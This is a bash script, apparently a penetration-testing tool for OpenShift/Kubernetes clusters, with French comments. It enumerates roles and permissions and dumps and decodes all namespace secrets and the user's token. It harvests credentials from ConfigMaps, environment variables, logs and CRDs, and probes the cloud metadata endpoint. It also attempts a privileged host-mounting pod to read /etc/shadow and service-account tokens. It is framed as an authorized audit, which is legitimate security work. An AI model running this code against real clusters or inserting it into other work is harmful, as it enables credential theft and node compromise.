#!/bin/bash

# ============================================================================
#
#   ██████╗  ██████╗    ███████╗███╗   ██╗██╗   ██╗███╗   ███╗
#  ██╔═══██╗██╔════╝    ██╔════╝████╗  ██║██║   ██║████╗ ████║
#  ██║   ██║██║         █████╗  ██╔██╗ ██║██║   ██║██╔████╔██║
#  ██║   ██║██║         ██╔══╝  ██║╚██╗██║██║   ██║██║╚██╔╝██║
#  ╚██████╔╝╚██████╗    ███████╗██║ ╚████║╚██████╔╝██║  ╚═╝ ██║
#   ╚═════╝  ╚═════╝    ╚══════╝╚═╝  ╚═══╝ ╚═════╝ ╚═╝     ╚═╝
#
#  OpenShift / Kubernetes Security Enumeration & Audit Script
#  Usage: ./oc_enum.sh [namespace]
#
# ============================================================================

set -o pipefail

# --- Couleurs ---
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
MAGENTA='\033[0;35m'
NC='\033[0m'
BOLD='\033[1m'

# --- Config ---
NS="${1:-$(oc project -q 2>/dev/null || echo 'default')}"
TIMESTAMP=$(date +%Y%m%d_%H%M%S)
OUTDIR="oc_enum_${TIMESTAMP}"
mkdir -p "$OUTDIR"
LOGFILE="${OUTDIR}/full_report.txt"
touch "$LOGFILE"

# --- Helpers ---
banner() {
  local msg="$1"
  local pad
  pad=$(printf '%*s' $((58 - ${#msg})) '')
  echo ""
  echo -e "${MAGENTA}${BOLD}╔══════════════════════════════════════════════════════════════╗${NC}"
  echo -e "${MAGENTA}${BOLD}║  ${msg}${pad}║${NC}"
  echo -e "${MAGENTA}${BOLD}╚══════════════════════════════════════════════════════════════╝${NC}"
  echo ""
}

section() {
  echo ""
  echo -e "${CYAN}${BOLD}--- $1 ---${NC}"
  echo ""
}

ok()   { echo -e "  ${GREEN}[✔] $1${NC}"; }
warn() { echo -e "  ${YELLOW}[!] $1${NC}"; }
fail() { echo -e "  ${RED}[✘] $1${NC}"; }
info() { echo -e "  ${BLUE}[i] $1${NC}"; }

run() {
  local desc="$1"
  shift
  local cmd="$*"
  echo -e "  ${BLUE}[>] ${desc}${NC}"
  local result
  result=$(eval "$cmd" 2>&1)
  local rc=$?
  if [ $rc -eq 0 ] && [ -n "$result" ]; then
    echo "$result" | head -50
    echo -e "  ${GREEN}[✔] Succès${NC}"
    printf "\n=== %s ===\n%s\n" "$desc" "$result" >> "$LOGFILE"
    return 0
  else
    echo -e "  ${RED}[✘] Échoué ou vide${NC}"
    printf "\n=== %s === [ECHEC]\n" "$desc" >> "$LOGFILE"
    return 1
  fi
}

# can-i helper : oc auth can-i retourne "yes"/"no" en texte avec RC=0 dans les deux cas sur certaines versions
can_i() {
  local result
  result=$(oc auth can-i "$@" 2>/dev/null)
  if [ "$result" = "yes" ]; then
    return 0
  else
    return 1
  fi
}

run_check() {
  local desc="$1"
  local cmd="$2"
  local expected="$3"   # "ok" = devrait réussir, "fail" = devrait échouer
  local role="$4"

  echo -e "  ${BLUE}[>] ${desc}${NC}"

  local result
  local rc
  # Si la commande est un can-i, on traite le texte "yes"/"no"
  if echo "$cmd" | grep -q "oc auth can-i"; then
    result=$(eval "$cmd" 2>&1)
    if [ "$result" = "yes" ]; then
      rc=0
    else
      rc=1
    fi
  else
    result=$(eval "$cmd" 2>&1)
    rc=$?
    # Vérifier aussi si le résultat contient "Forbidden" ou "cannot"
    if echo "$result" | grep -qiE '(forbidden|cannot|error|unauthorized)'; then
      rc=1
    fi
  fi

  local success=false
  if [ $rc -eq 0 ] && [ -n "$result" ]; then
    success=true
  fi

  if $success; then
    if [ "$expected" = "ok" ]; then
      ok "NORMAL — Autorisé (attendu pour ${role})"
    else
      warn "ANORMAL — Autorisé alors que ça ne devrait PAS l'être pour ${role}"
    fi
    echo "$result" | head -30
    printf "\n=== %s ===\n%s\n" "$desc" "$result" >> "$LOGFILE"
    return 0
  else
    if [ "$expected" = "fail" ]; then
      ok "NORMAL — Refusé (attendu pour ${role})"
    else
      fail "ANORMAL — Refusé alors que ça DEVRAIT être autorisé pour ${role}"
    fi
    printf "\n=== %s === [REFUSÉ]\n" "$desc" >> "$LOGFILE"
    return 1
  fi
}

# Décodage base64 des secrets avec fallback si pas de python3
decode_secret() {
  local secret_name="$1"
  local ns="$2"
  local json
  json=$(oc get secret "$secret_name" -n "$ns" -o json 2>/dev/null)
  if [ -z "$json" ]; then
    return 1
  fi

  local stype
  stype=$(echo "$json" | grep '"type"' | head -1 | sed 's/.*: *"\(.*\)".*/\1/')
  info "Secret: ${secret_name} (type: ${stype})"

  if command -v python3 &>/dev/null; then
    echo "$json" | python3 -c "
import sys, json, base64
try:
    d = json.load(sys.stdin).get('data', {})
    for k, v in d.items():
        try:
            print(f'  {k} = {base64.b64decode(v).decode()}')
        except Exception:
            print(f'  {k} = [binary data]')
except Exception as e:
    print(f'  [erreur parsing: {e}]')
" 2>/dev/null
  elif command -v base64 &>/dev/null; then
    # Fallback avec base64 cli
    local keys
    keys=$(echo "$json" | grep -o '"[^"]*":' | grep -v '"type"\|"metadata"\|"apiVersion"\|"kind"' | tr -d '":')
    echo "$json" | grep -E '^\s+"[^"]+":' | while IFS= read -r line; do
      local key val decoded
      key=$(echo "$line" | sed 's/.*"\([^"]*\)".*/\1/')
      val=$(echo "$line" | sed 's/.*: *"\(.*\)".*/\1/' | tr -d ',')
      decoded=$(echo "$val" | base64 -d 2>/dev/null)
      if [ $? -eq 0 ] && [ -n "$decoded" ]; then
        echo "  ${key} = ${decoded}"
      else
        echo "  ${key} = [binary data]"
      fi
    done
  else
    warn "Ni python3 ni base64 disponible pour décoder"
  fi
}

# ============================================================================
# Vérification prérequis
# ============================================================================
check_prereqs() {
  if ! command -v oc &>/dev/null; then
    echo -e "${RED}[FATAL] 'oc' non trouvé dans le PATH${NC}"
    exit 1
  fi

  if ! oc whoami &>/dev/null; then
    echo -e "${RED}[FATAL] Non authentifié. Exécutez 'oc login' d'abord.${NC}"
    exit 1
  fi
}

# ============================================================================
# Détection du rôle
# ============================================================================
detect_role() {
  banner "DÉTECTION DU RÔLE"

  local can_secrets=false
  local can_create_pods=false
  local can_nodes=false
  local can_admin=false

  can_i get secrets -n "$NS" && can_secrets=true
  can_i create pods -n "$NS" && can_create_pods=true
  can_i get nodes && can_nodes=true
  can_i '*' '*' && can_admin=true

  if $can_admin; then
    ROLE="cluster-admin"
    warn "RÔLE DÉTECTÉ : cluster-admin (accès total)"
  elif $can_secrets && $can_create_pods; then
    ROLE="admin"
    info "RÔLE DÉTECTÉ : admin namespace"
  elif $can_create_pods; then
    ROLE="edit"
    info "RÔLE DÉTECTÉ : edit"
  else
    ROLE="readonly"
    info "RÔLE DÉTECTÉ : readonly (view)"
  fi

  echo ""
  info "Namespace cible : ${NS}"
  info "Rôle détecté    : ${ROLE}"
  info "Output dir      : ${OUTDIR}"
  echo ""
}

# ============================================================================
#  1 — CONTEXTE & IDENTITÉ
# ============================================================================
enum_context() {
  banner "1 — CONTEXTE & IDENTITÉ"

  run "Utilisateur courant" "oc whoami"
  run "Token courant" "oc whoami -t"
  run "Contexte courant" "oc config current-context"
  run "Cluster info" "oc cluster-info 2>/dev/null || oc status"
  run "Version serveur" "oc version"
  run "Projet courant" "oc project"
  run "Tous les projets accessibles" "oc projects"
}

# ============================================================================
#  2 — RBAC & PERMISSIONS
# ============================================================================
enum_rbac() {
  banner "2 — RBAC & PERMISSIONS"

  section "Permissions dans le namespace"
  run "can-i --list (namespace)" "oc auth can-i --list -n ${NS}"

  section "Permissions cluster-wide"
  run "can-i --list (cluster)" "oc auth can-i --list"

  section "Tests de permissions critiques"

  if [ "$ROLE" = "readonly" ]; then
    run_check "Lire les pods"         "oc get pods -n ${NS}"                             "ok"   "readonly"
    run_check "Lire les secrets"      "oc get secrets -n ${NS}"                          "fail" "readonly"
    run_check "Créer un pod"          "oc auth can-i create pods -n ${NS}"               "fail" "readonly"
    run_check "Exec dans un pod"      "oc auth can-i create pods/exec -n ${NS}"          "fail" "readonly"
    run_check "Lire les nodes"        "oc get nodes"                                     "fail" "readonly"
    run_check "Lire les namespaces"   "oc get namespaces"                                "fail" "readonly"
    run_check "Lire les clusterroles" "oc get clusterroles"                              "fail" "readonly"
    run_check "Créer rolebinding"     "oc auth can-i create rolebindings -n ${NS}"       "fail" "readonly"
    run_check "Modifier deployments"  "oc auth can-i patch deployments -n ${NS}"         "fail" "readonly"
    run_check "Supprimer pods"        "oc auth can-i delete pods -n ${NS}"               "fail" "readonly"
  elif [ "$ROLE" = "admin" ] || [ "$ROLE" = "edit" ]; then
    run_check "Lire les pods"         "oc get pods -n ${NS}"                             "ok"   "${ROLE}"
    run_check "Lire les secrets"      "oc get secrets -n ${NS}"                          "ok"   "${ROLE}"
    run_check "Créer un pod"          "oc auth can-i create pods -n ${NS}"               "ok"   "${ROLE}"
    run_check "Exec dans un pod"      "oc auth can-i create pods/exec -n ${NS}"          "ok"   "${ROLE}"
    run_check "Lire les nodes"        "oc get nodes"                                     "fail" "${ROLE}"
    run_check "Accès cluster-admin"   "oc auth can-i '*' '*'"                            "fail" "${ROLE}"
    run_check "Créer clusterrole"     "oc auth can-i create clusterroles"                "fail" "${ROLE}"
    run_check "Modifier SCC"          "oc auth can-i update scc"                         "fail" "${ROLE}"
  elif [ "$ROLE" = "cluster-admin" ]; then
    run_check "Accès total"           "oc auth can-i '*' '*'"                            "ok"   "cluster-admin"
    run_check "Lire les secrets"      "oc get secrets -n ${NS}"                          "ok"   "cluster-admin"
    run_check "Lire les nodes"        "oc get nodes"                                     "ok"   "cluster-admin"
  fi

  section "RoleBindings & ClusterRoleBindings"
  run "RoleBindings dans ${NS}" "oc get rolebindings -n ${NS} -o wide"
  run "ClusterRoleBindings" "oc get clusterrolebindings -o wide 2>/dev/null | head -50"

  section "ServiceAccounts"
  run "ServiceAccounts dans ${NS}" "oc get sa -n ${NS}"
  run "Détails SA" "oc get sa -n ${NS} -o yaml"
}

# ============================================================================
#  3 — PODS & WORKLOADS
# ============================================================================
enum_pods() {
  banner "3 — PODS & WORKLOADS"

  run "Pods dans ${NS}" "oc get pods -n ${NS} -o wide"
  run "Tous les pods (all-namespaces)" "oc get pods --all-namespaces -o wide 2>/dev/null | head -80"
  run "Deployments" "oc get deployments -n ${NS} -o wide"
  run "DaemonSets" "oc get daemonsets -n ${NS} -o wide"
  run "StatefulSets" "oc get statefulsets -n ${NS} -o wide"
  run "ReplicaSets" "oc get rs -n ${NS} -o wide"
  run "Jobs" "oc get jobs -n ${NS}"
  run "CronJobs" "oc get cronjobs -n ${NS}"

  section "Analyse sécurité des pods"
  info "Recherche pods privileged / hostPID / hostNetwork / root..."

  local pods_json
  pods_json=$(oc get pods -n "$NS" -o json 2>/dev/null)
  if [ -z "$pods_json" ]; then
    fail "Impossible de récupérer les pods en JSON"
    return
  fi

  local pod_names
  pod_names=$(echo "$pods_json" | grep -o '"name": "[^"]*"' | head -100 | sed 's/"name": "//;s/"//')

  # Analyse par pod individuel pour éviter les faux positifs
  for POD in $(oc get pods -n "$NS" -o jsonpath='{.items[*].metadata.name}' 2>/dev/null); do
    local spec
    spec=$(oc get pod "$POD" -n "$NS" -o json 2>/dev/null)
    if [ -z "$spec" ]; then
      continue
    fi

    local priv hostpid hostnet hostpath runroot sa flags
    priv=$(echo "$spec" | grep -c '"privileged": true' || true)
    hostpid=$(echo "$spec" | grep -c '"hostPID": true' || true)
    hostnet=$(echo "$spec" | grep -c '"hostNetwork": true' || true)
    hostpath=$(echo "$spec" | grep -c '"hostPath"' || true)
    runroot=$(echo "$spec" | grep -c '"runAsUser": 0' || true)
    sa=$(echo "$spec" | grep -o '"serviceAccountName": "[^"]*"' | head -1 | sed 's/.*: "//;s/"//')

    flags=""
    [ "${priv:-0}" -gt 0 ] 2>/dev/null && flags="${flags} ${RED}PRIVILEGED${NC}"
    [ "${hostpid:-0}" -gt 0 ] 2>/dev/null && flags="${flags} ${RED}hostPID${NC}"
    [ "${hostnet:-0}" -gt 0 ] 2>/dev/null && flags="${flags} ${RED}hostNetwork${NC}"
    [ "${hostpath:-0}" -gt 0 ] 2>/dev/null && flags="${flags} ${YELLOW}hostPath${NC}"
    [ "${runroot:-0}" -gt 0 ] 2>/dev/null && flags="${flags} ${YELLOW}runAsRoot${NC}"

    if [ -n "$flags" ]; then
      warn "Pod: ${POD} →${flags} (sa: ${sa:-default})"
    fi
  done

  section "Images des conteneurs"
  run "Images" "oc get pods -n ${NS} -o jsonpath='{range .items[*]}{.metadata.name}{\"\t\"}{range .spec.containers[*]}{.image}{\"\t\"}{end}{\"\n\"}{end}'"
}

# ============================================================================
#  4 — SECRETS & CONFIGMAPS
# ============================================================================
enum_secrets() {
  banner "4 — SECRETS & CONFIGMAPS"

  section "Secrets"
  if [ "$ROLE" = "readonly" ]; then
    run_check "Lister les secrets" "oc get secrets -n ${NS}" "fail" "readonly"
  else
    run "Liste des secrets" "oc get secrets -n ${NS}"

    section "Dump des secrets (décodés)"
    local secret_list
    secret_list=$(oc get secrets -n "$NS" -o jsonpath='{.items[*].metadata.name}' 2>/dev/null)
    for SECRET in $secret_list; do
      decode_secret "$SECRET" "$NS"
      echo ""
    done
  fi

  section "ConfigMaps"
  run "Liste ConfigMaps" "oc get configmaps -n ${NS}"

  info "Recherche de creds dans ConfigMaps..."
  local cm_list
  cm_list=$(oc get configmaps -n "$NS" -o jsonpath='{.items[*].metadata.name}' 2>/dev/null)
  for CM in $cm_list; do
    local data
    data=$(oc get configmap "$CM" -n "$NS" -o yaml 2>/dev/null)
    local matches
    matches=$(echo "$data" | grep -iE '(password|secret|token|key|credential|jdbc|connection_string|api_key|private)' 2>/dev/null || true)
    if [ -n "$matches" ]; then
      warn "ConfigMap sensible: ${CM}"
      echo "$matches" | head -10
      printf "\n=== ConfigMap: %s ===\n%s\n" "$CM" "$matches" >> "$LOGFILE"
    fi
  done
}

# ============================================================================
#  5 — VARIABLES D'ENVIRONNEMENT
# ============================================================================
enum_env() {
  banner "5 — VARIABLES D'ENVIRONNEMENT"

  # Seulement les pods Running
  local running_pods
  running_pods=$(oc get pods -n "$NS" --field-selector=status.phase=Running -o jsonpath='{.items[*].metadata.name}' 2>/dev/null)

  if [ -z "$running_pods" ]; then
    info "Aucun pod Running dans ${NS}"
    return
  fi

  for POD in $running_pods; do
    local containers
    containers=$(oc get pod "$POD" -n "$NS" -o jsonpath='{.spec.containers[*].name}' 2>/dev/null)
    for CONTAINER in $containers; do
      local env_data=""

      # Méthode 1 : exec env
      env_data=$(oc exec "$POD" -c "$CONTAINER" -n "$NS" -- env 2>/dev/null) || true

      # Méthode 2 : fallback set env --list
      if [ -z "$env_data" ]; then
        env_data=$(oc set env "pod/${POD}" -n "$NS" --list -c "$CONTAINER" 2>/dev/null) || true
      fi

      if [ -z "$env_data" ]; then
        continue
      fi

      local sensitive
      sensitive=$(echo "$env_data" | grep -iE '(password|secret|token|key|credential|api_key|private|jdbc|database_url|aws_|azure_|gcp_)' 2>/dev/null || true)
      if [ -n "$sensitive" ]; then
        warn "Pod: ${POD} / Container: ${CONTAINER}"
        echo "$sensitive"
        printf "\n=== ENV %s/%s ===\n%s\n" "$POD" "$CONTAINER" "$sensitive" >> "${OUTDIR}/env_secrets.txt"
      fi
    done
  done
}

# ============================================================================
#  6 — RÉSEAU & ROUTES
# ============================================================================
enum_network() {
  banner "6 — RÉSEAU & ROUTES"

  run "Services" "oc get svc -n ${NS} -o wide"
  run "Routes" "oc get routes -n ${NS} -o wide"
  run "Ingress" "oc get ingress -n ${NS} -o wide"
  run "NetworkPolicies" "oc get networkpolicies -n ${NS} -o yaml"
  run "Endpoints" "oc get endpoints -n ${NS}"

  section "Analyse des routes"
  local route_data
  route_data=$(oc get routes -n "$NS" -o jsonpath='{range .items[*]}{"ROUTE: "}{.metadata.name}{" HOST: "}{.spec.host}{" TLS: "}{.spec.tls.termination}{"\n"}{end}' 2>/dev/null || true)
  if [ -n "$route_data" ]; then
    echo "$route_data"
  else
    info "Aucune route trouvée"
  fi

  section "Test SSRF — Metadata cloud"
  local test_pods
  test_pods=$(oc get pods -n "$NS" --field-selector=status.phase=Running -o jsonpath='{.items[*].metadata.name}' 2>/dev/null)

  local count=0
  for POD in $test_pods; do
    if [ $count -ge 3 ]; then break; fi
    info "Test metadata depuis ${POD}..."

    local meta_result
    meta_result=$(oc exec "$POD" -n "$NS" -- curl -s --max-time 3 http://169.254.169.254/latest/meta-data/ 2>/dev/null) || true

    if [ -n "$meta_result" ] && ! echo "$meta_result" | grep -qiE '(timeout|refused|error|command not found)'; then
      fail "SSRF METADATA ACCESSIBLE depuis ${POD} !"
      echo "$meta_result" | head -20
      printf "\n=== SSRF METADATA %s ===\n%s\n" "$POD" "$meta_result" >> "$LOGFILE"
    else
      # Essai avec wget si curl pas dispo
      meta_result=$(oc exec "$POD" -n "$NS" -- wget -qO- --timeout=3 http://169.254.169.254/latest/meta-data/ 2>/dev/null) || true
      if [ -n "$meta_result" ] && ! echo "$meta_result" | grep -qiE '(timeout|refused|error)'; then
        fail "SSRF METADATA ACCESSIBLE depuis ${POD} (wget) !"
        echo "$meta_result" | head -20
      else
        ok "Metadata non accessible depuis ${POD}"
      fi
    fi
    count=$((count + 1))
  done
}

# ============================================================================
#  7 — SCC (SecurityContextConstraints)
# ============================================================================
enum_scc() {
  banner "7 — SCC (SecurityContextConstraints)"

  run "Liste SCC" "oc get scc"
  run "Détails SCC" "oc get scc -o yaml"

  section "SCC par ServiceAccount"
  local sa_list
  sa_list=$(oc get sa -n "$NS" -o jsonpath='{.items[*].metadata.name}' 2>/dev/null)
  for SA in $sa_list; do
    local scc_check
    scc_check=$(oc adm policy who-can use scc/privileged 2>/dev/null | grep "$SA" || true)
    if [ -n "$scc_check" ]; then
      warn "SA ${SA} peut utiliser SCC privileged !"
    fi
  done

  run "Qui peut utiliser SCC privileged" "oc adm policy who-can use scc/privileged"
  run "Qui peut utiliser SCC anyuid" "oc adm policy who-can use scc/anyuid"
}

# ============================================================================
#  8 — STOCKAGE
# ============================================================================
enum_storage() {
  banner "8 — STOCKAGE"

  run "PersistentVolumeClaims" "oc get pvc -n ${NS}"
  run "PersistentVolumes" "oc get pv"

  section "Recherche de montages sensibles"
  local pod_list
  pod_list=$(oc get pods -n "$NS" -o jsonpath='{.items[*].metadata.name}' 2>/dev/null)
  for POD in $pod_list; do
    local mounts
    mounts=$(oc get pod "$POD" -n "$NS" -o json 2>/dev/null | grep -E '(hostPath|mountPath|nfs|"secret"|configMap)' || true)
    if [ -n "$mounts" ]; then
      info "Pod ${POD} montages:"
      echo "$mounts" | head -10
    fi
  done
}

# ============================================================================
#  9 — LOGS
# ============================================================================
enum_logs() {
  banner "9 — LOGS (recherche credentials)"

  local pod_list
  pod_list=$(oc get pods -n "$NS" --field-selector=status.phase=Running -o jsonpath='{.items[*].metadata.name}' 2>/dev/null)

  local count=0
  for POD in $pod_list; do
    if [ $count -ge 10 ]; then break; fi

    local logs
    logs=$(oc logs "$POD" -n "$NS" --tail=200 2>/dev/null) || true
    if [ -z "$logs" ]; then
      continue
    fi

    local sensitive
    sensitive=$(echo "$logs" | grep -iE '(password|secret|token|api.key|credential|bearer|authorization|private.key|jdbc)' 2>/dev/null | head -5 || true)
    if [ -n "$sensitive" ]; then
      warn "Credentials dans les logs de ${POD}:"
      echo "$sensitive"
      printf "\n=== LOGS %s ===\n%s\n" "$POD" "$sensitive" >> "${OUTDIR}/log_secrets.txt"
    fi
    count=$((count + 1))
  done
}

# ============================================================================
#  10 — CRDs
# ============================================================================
enum_crds() {
  banner "10 — CUSTOM RESOURCE DEFINITIONS"

  run "Liste CRDs" "oc get crds -o name 2>/dev/null | head -50"

  section "CRDs sensibles"
  local crd_list
  crd_list=$(oc get crds -o jsonpath='{.items[*].metadata.name}' 2>/dev/null)

  if [ -z "$crd_list" ]; then
    info "Aucune CRD accessible"
    return
  fi

  for CRD in $crd_list; do
    local resource
    resource=$(oc get crd "$CRD" -o jsonpath='{.spec.names.plural}' 2>/dev/null)
    if [ -z "$resource" ]; then
      continue
    fi

    local data
    data=$(oc get "$resource" --all-namespaces -o yaml 2>/dev/null) || true
    if [ -z "$data" ]; then
      continue
    fi

    local matches
    matches=$(echo "$data" | grep -iE '(password|token|secret|key|credential|jdbc|connection|aws|private)' 2>/dev/null || true)
    if [ -n "$matches" ]; then
      warn "CRD sensible: ${resource} (${CRD})"
      echo "$matches" | head -10
      printf "\n=== CRD: %s ===\n%s\n" "$CRD" "$data" >> "${OUTDIR}/crd_secrets.txt"
    fi
  done
}

# ============================================================================
#  11 — POD DE TEST PRIVILEGIÉ (admin/edit seulement)
# ============================================================================
create_test_pod() {
  banner "11 — CRÉATION POD DE TEST"

  if [ "$ROLE" = "readonly" ]; then
    run_check "Créer un pod de test" "oc auth can-i create pods -n ${NS}" "fail" "readonly"
    return
  fi

  local pod_name="sec-test-$(date +%s)"
  info "Tentative création pod privilegié: ${pod_name}"

  # Essai 1: Pod privilegié complet
  local yaml_priv
  yaml_priv=$(cat <<ENDOFYAML
apiVersion: v1
kind: Pod
metadata:
  name: ${pod_name}
  labels:
    app: sec-audit-test
spec:
  hostPID: true
  hostNetwork: true
  containers:
  - name: pwn
    image: alpine
    command: ["sleep", "300"]
    securityContext:
      privileged: true
      runAsUser: 0
    volumeMounts:
    - name: hostfs
      mountPath: /host
  volumes:
  - name: hostfs
    hostPath:
      path: /
  serviceAccountName: default
  automountServiceAccountToken: true
ENDOFYAML
)

  local create_result
  create_result=$(echo "$yaml_priv" | oc apply -n "$NS" -f - 2>&1)
  local create_rc=$?

  if [ $create_rc -eq 0 ] && ! echo "$create_result" | grep -qiE '(forbidden|denied|error|cannot)'; then
    fail "Pod PRIVILEGIÉ créé ! (hostPID + hostNetwork + privileged + hostPath /)"
    info "Attente démarrage..."
    sleep 12

    # Vérifier que le pod est Running
    local pod_status
    pod_status=$(oc get pod "$pod_name" -n "$NS" -o jsonpath='{.status.phase}' 2>/dev/null)
    info "Status du pod: ${pod_status}"

    if [ "$pod_status" = "Running" ]; then
      section "Exploration depuis le pod privilegié"
      run "Token SA monté" "oc exec ${pod_name} -n ${NS} -- cat /var/run/secrets/kubernetes.io/serviceaccount/token"
      run "Fichiers host /etc/shadow" "oc exec ${pod_name} -n ${NS} -- cat /host/etc/shadow"
      run "Fichiers host /etc/kubernetes" "oc exec ${pod_name} -n ${NS} -- ls -la /host/etc/kubernetes/"
      run "Processus host" "oc exec ${pod_name} -n ${NS} -- ps auxww"
      run "Réseau host" "oc exec ${pod_name} -n ${NS} -- cat /host/etc/hosts"
      run "Variables env" "oc exec ${pod_name} -n ${NS} -- env"
      run "Metadata cloud (curl)" "oc exec ${pod_name} -n ${NS} -- curl -s --max-time 3 http://169.254.169.254/latest/meta-data/"
      run "Metadata cloud (wget)" "oc exec ${pod_name} -n ${NS} -- wget -qO- --timeout=3 http://169.254.169.254/latest/meta-data/"
    else
      warn "Pod créé mais status: ${pod_status}"
    fi

    info "Nettoyage du pod de test..."
    oc delete pod "$pod_name" -n "$NS" --force --grace-period=0 2>/dev/null || true
  else
    info "Pod privilegié refusé (SCC OK). Essai pod standard..."

    local pod_name_std="${pod_name}-std"
    local yaml_std
    yaml_std=$(cat <<ENDOFYAML2
apiVersion: v1
kind: Pod
metadata:
  name: ${pod_name_std}
  labels:
    app: sec-audit-test
spec:
  containers:
  - name: test
    image: alpine
    command: ["sleep", "120"]
  automountServiceAccountToken: true
ENDOFYAML2
)

    local create_result2
    create_result2=$(echo "$yaml_std" | oc apply -n "$NS" -f - 2>&1)
    local create_rc2=$?

    if [ $create_rc2 -eq 0 ] && ! echo "$create_result2" | grep -qiE '(forbidden|denied|error|cannot)'; then
      ok "Pod standard créé (pas de privilèges élevés — SCC bloque correctement)"
      sleep 10

      local pod_status2
      pod_status2=$(oc get pod "$pod_name_std" -n "$NS" -o jsonpath='{.status.phase}' 2>/dev/null)
      info "Status: ${pod_status2}"

      if [ "$pod_status2" = "Running" ]; then
        run "Token SA" "oc exec ${pod_name_std} -n ${NS} -- cat /var/run/secrets/kubernetes.io/serviceaccount/token"
        run "Env" "oc exec ${pod_name_std} -n ${NS} -- env"
        run "DNS interne" "oc exec ${pod_name_std} -n ${NS} -- cat /etc/resolv.conf"
        run "Test metadata (curl)" "oc exec ${pod_name_std} -n ${NS} -- curl -s --max-time 3 http://169.254.169.254/latest/meta-data/"
        run "Test metadata (wget)" "oc exec ${pod_name_std} -n ${NS} -- wget -qO- --timeout=3 http://169.254.169.254/latest/meta-data/"
      fi

      oc delete pod "$pod_name_std" -n "$NS" --force --grace-period=0 2>/dev/null || true
    else
      ok "Impossible de créer un pod (même standard)"
    fi
  fi
}

# ============================================================================
#  12 — POINTS POSITIFS
# ============================================================================
enum_positives() {
  banner "12 — POINTS POSITIFS DE SÉCURITÉ"

  echo -e "${GREEN}${BOLD}Contrôles de sécurité efficaces identifiés :${NC}"
  echo ""

  # RBAC
  if ! can_i '*' '*'; then
    ok "Pas d'accès cluster-admin"
  fi

  if [ "$ROLE" = "readonly" ]; then
    if ! can_i get secrets -n "$NS"; then
      ok "Secrets non accessibles en readonly"
    fi
    if ! can_i create pods -n "$NS"; then
      ok "Création de pods interdite en readonly"
    fi
    if ! can_i create pods/exec -n "$NS"; then
      ok "Exec dans les pods interdit en readonly"
    fi
    if ! can_i delete pods -n "$NS"; then
      ok "Suppression de pods interdite en readonly"
    fi
    if ! can_i create rolebindings -n "$NS"; then
      ok "Création de rolebindings interdite en readonly"
    fi
  fi

  # Nodes
  if ! oc get nodes &>/dev/null; then
    ok "Nodes non listables"
  fi

  # Namespaces
  if ! oc get namespaces &>/dev/null; then
    ok "Namespaces non listables"
  fi

  # SCC — pods privilegiés
  local pods_json
  pods_json=$(oc get pods -n "$NS" -o json 2>/dev/null)
  if [ -n "$pods_json" ]; then
    local priv_count
    priv_count=$(echo "$pods_json" | grep -c '"privileged": true' || true)
    if [ "${priv_count:-0}" -eq 0 ] 2>/dev/null; then
      ok "Aucun pod privilegié dans le namespace"
    fi

    local hostpid_count
    hostpid_count=$(echo "$pods_json" | grep -c '"hostPID": true' || true)
    if [ "${hostpid_count:-0}" -eq 0 ] 2>/dev/null; then
      ok "Aucun pod avec hostPID"
    fi

    local hostnet_count
    hostnet_count=$(echo "$pods_json" | grep -c '"hostNetwork": true' || true)
    if [ "${hostnet_count:-0}" -eq 0 ] 2>/dev/null; then
      ok "Aucun pod avec hostNetwork"
    fi
  fi

  # NetworkPolicies
  local np_count
  np_count=$(oc get networkpolicies -n "$NS" --no-headers 2>/dev/null | wc -l || true)
  if [ "${np_count:-0}" -gt 0 ] 2>/dev/null; then
    ok "NetworkPolicies en place (${np_count} règles)"
  else
    warn "Aucune NetworkPolicy dans le namespace"
  fi

  # Metadata cloud
  info "Test metadata déjà effectué dans la section réseau"

  echo ""
}

# ============================================================================
#  13 — RÉSUMÉ
# ============================================================================
summary() {
  banner "RÉSUMÉ"

  echo -e "${BOLD}Namespace:${NC}  ${NS}"
  echo -e "${BOLD}Rôle:${NC}      ${ROLE}"
  echo -e "${BOLD}Date:${NC}      $(date)"
  echo -e "${BOLD}Output:${NC}    ${OUTDIR}/"
  echo ""
  echo -e "${BOLD}Fichiers générés :${NC}"
  ls -lah "$OUTDIR/"
  echo ""

  # Compter les findings
  local warnings
  warnings=$(grep -c '\[!\]' "${OUTDIR}/console_output.txt" 2>/dev/null || echo "0")
  local fails
  fails=$(grep -c '\[✘\]' "${OUTDIR}/console_output.txt" 2>/dev/null || echo "0")
  local oks
  oks=$(grep -c '\[✔\]' "${OUTDIR}/console_output.txt" 2>/dev/null || echo "0")

  echo -e "${GREEN}[✔] Succès/OK:  ${oks}${NC}"
  echo -e "${YELLOW}[!] Warnings:   ${warnings}${NC}"
  echo -e "${RED}[✘] Échecs:     ${fails}${NC}"
  echo ""
  echo -e "${YELLOW}${BOLD}Rappel : toutes les actions doivent respecter le scope autorisé.${NC}"
}

# ============================================================================
#  MAIN
# ============================================================================
main() {
  echo -e "${MAGENTA}${BOLD}"
  cat <<'BANNER'
   ██████╗  ██████╗    ███████╗███╗   ██╗██╗   ██╗███╗   ███╗
  ██╔═══██╗██╔════╝    ██╔════╝████╗  ██║██║   ██║████╗ ████║
  ██║   ██║██║         █████╗  ██╔██╗ ██║██║   ██║██╔████╔██║
  ██║   ██║██║         ██╔══╝  ██║╚██╗██║██║   ██║██║╚██╔╝██║
  ╚██████╔╝╚██████╗    ███████╗██║ ╚████║╚██████╔╝██║  ╚═╝ ██║
   ╚═════╝  ╚═════╝    ╚══════╝╚═╝  ╚═══╝ ╚═════╝ ╚═╝     ╚═╝
BANNER
  echo -e "${NC}"
  echo -e "${CYAN}  OpenShift Security Enumeration Script${NC}"
  echo -e "${CYAN}  $(date)${NC}"
  echo ""

  check_prereqs
  detect_role
  enum_context
  enum_rbac
  enum_pods
  enum_secrets
  enum_env
  enum_network
  enum_scc
  enum_storage
  enum_logs
  enum_crds
  create_test_pod
  enum_positives
  summary
}

main 2>&1 | tee "${OUTDIR}/console_output.txt"
